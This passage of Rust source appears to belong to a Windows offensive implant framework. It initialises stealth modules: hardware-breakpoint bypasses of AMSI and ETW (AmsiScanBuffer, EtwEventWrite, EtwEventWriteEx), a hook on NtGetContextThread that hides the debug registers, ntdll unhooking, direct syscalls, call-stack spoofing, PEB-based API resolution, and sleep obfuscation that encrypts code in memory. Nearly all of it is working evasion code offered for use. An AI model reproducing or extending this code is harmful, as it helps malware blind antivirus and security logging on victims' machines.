                    log::info!("[HWBP] ETW Ex bypass installed (DR2 = EtwEventWriteEx)");
                    true
                }
                -2 => {
                    log::debug!("[HWBP] EtwEventWriteEx not found (optional, non-critical)");
                    true  // non-critical
                }
                _ => {
                    log::warn!("[HWBP] ETW Ex bypass failed: error {}", result);
                    false
                }
            }
        }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn install_etw_ex() -> bool { true }

    /// Install all available hardware breakpoint bypasses.
    ///
    /// Installs AMSI (DR0) + ETW (DR1) + ETW Ex (DR2) in sequence.
    /// Returns true if at least AMSI and ETW bypasses succeeded.
    pub fn install_all() -> bool {
        let amsi_ok = install_amsi();
        let etw_ok = install_etw();
        let _etw_ex_ok = install_etw_ex();  // optional

        if amsi_ok && etw_ok {
            log::info!("[HWBP] All patchless bypasses installed");
        }

        amsi_ok && etw_ok
    }

    /// Remove all hardware breakpoints, unregister VEH, and remove DR concealment hook.
    ///
    /// Clears DR0-DR3, removes the vectored exception handler, restores
    /// NtGetContextThread to its original state.
    /// Safe to call multiple times.
    #[cfg(target_os = "windows")]
    pub fn remove_all() {
        // SAFETY: hwbp_remove_all clears debug registers via SetThreadContext,
        // calls RemoveVectoredExceptionHandler, and restores NtGetContextThread.
        // All are safe Win32 calls.
        unsafe {
            super::hwbp_remove_all();
            log::info!("[HWBP] All hardware breakpoints removed, VEH unregistered, DR hook restored");
        }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn remove_all() {}

    /// Get the current bypass status as a bitmask.
    ///
    /// Returns:
    /// - bit 0 (1): AMSI bypass active (DR0 = AmsiScanBuffer)
    /// - bit 1 (2): ETW bypass active (DR1 = EtwEventWrite)
    /// - bit 2 (4): ETW Ex bypass active (DR2 = EtwEventWriteEx)
    /// - bit 3 (8): DR concealment hook active (NtGetContextThread hooked)
    /// - 0: nothing active
    #[cfg(target_os = "windows")]
    pub fn status() -> u32 {
        // SAFETY: hwbp_get_status reads boolean flags. No side effects.
        unsafe { super::hwbp_get_status() as u32 }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn status() -> u32 { 0 }

    /// Check if any hardware breakpoint bypass is active.
    pub fn is_active() -> bool {
        status() > 0
    }
}

/// Initialize all native stealth modules including direct syscalls, GhostStack, and HWBP bypass
pub fn init_all() -> bool {
    log::info!("[Native] Initializing ALL native stealth modules...");

    // First init unhooking
    let unhook_ok = init();

    // Then init direct syscalls
    #[cfg(target_os = "windows")]
    {
        let syscall_count = direct_syscall::init();
        log::info!("[Native] Direct syscalls: {} resolved", syscall_count);

        // Log some SSNs for verification
        if let Some(ssn) = direct_syscall::get_syscall_number("NtAllocateVirtualMemory") {
            log::info!("[Native] NtAllocateVirtualMemory SSN: 0x{:X}", ssn);
        }
        if let Some(ssn) = direct_syscall::get_syscall_number("NtProtectVirtualMemory") {
            log::info!("[Native] NtProtectVirtualMemory SSN: 0x{:X}", ssn);
        }

        // Init GhostStack (call stack spoofing)
        if ghoststack::init() {
            log::info!("[Native] GhostStack initialized -- stack spoofing available");
        } else {
            log::warn!("[Native] GhostStack init failed -- stack spoofing unavailable");
        }

        // Init HWBP bypass (patchless AMSI/ETW bypass)
        if hwbp_bypass::install_all() {
            log::info!("[Native] HWBP bypass initialized -- patchless AMSI/ETW active");
        } else {
            log::warn!("[Native] HWBP bypass partially failed -- falling back to memory patches");
        }

        // Init PEB resolver (import-free API resolution)
        if peb_resolver::init() {
            log::info!("[Native] PEB resolver initialized -- import-free API resolution active");
        } else {
            log::warn!("[Native] PEB resolver init failed");
        }

        // Init Foliage sleep (APC-based sleep obfuscation)
        if foliage::init() {
            log::info!("[Native] Foliage sleep initialized -- .text encryption during sleep active");
        } else {
            log::warn!("[Native] Foliage sleep init failed -- falling back to standard sleep");
        }
    }

    unhook_ok
}
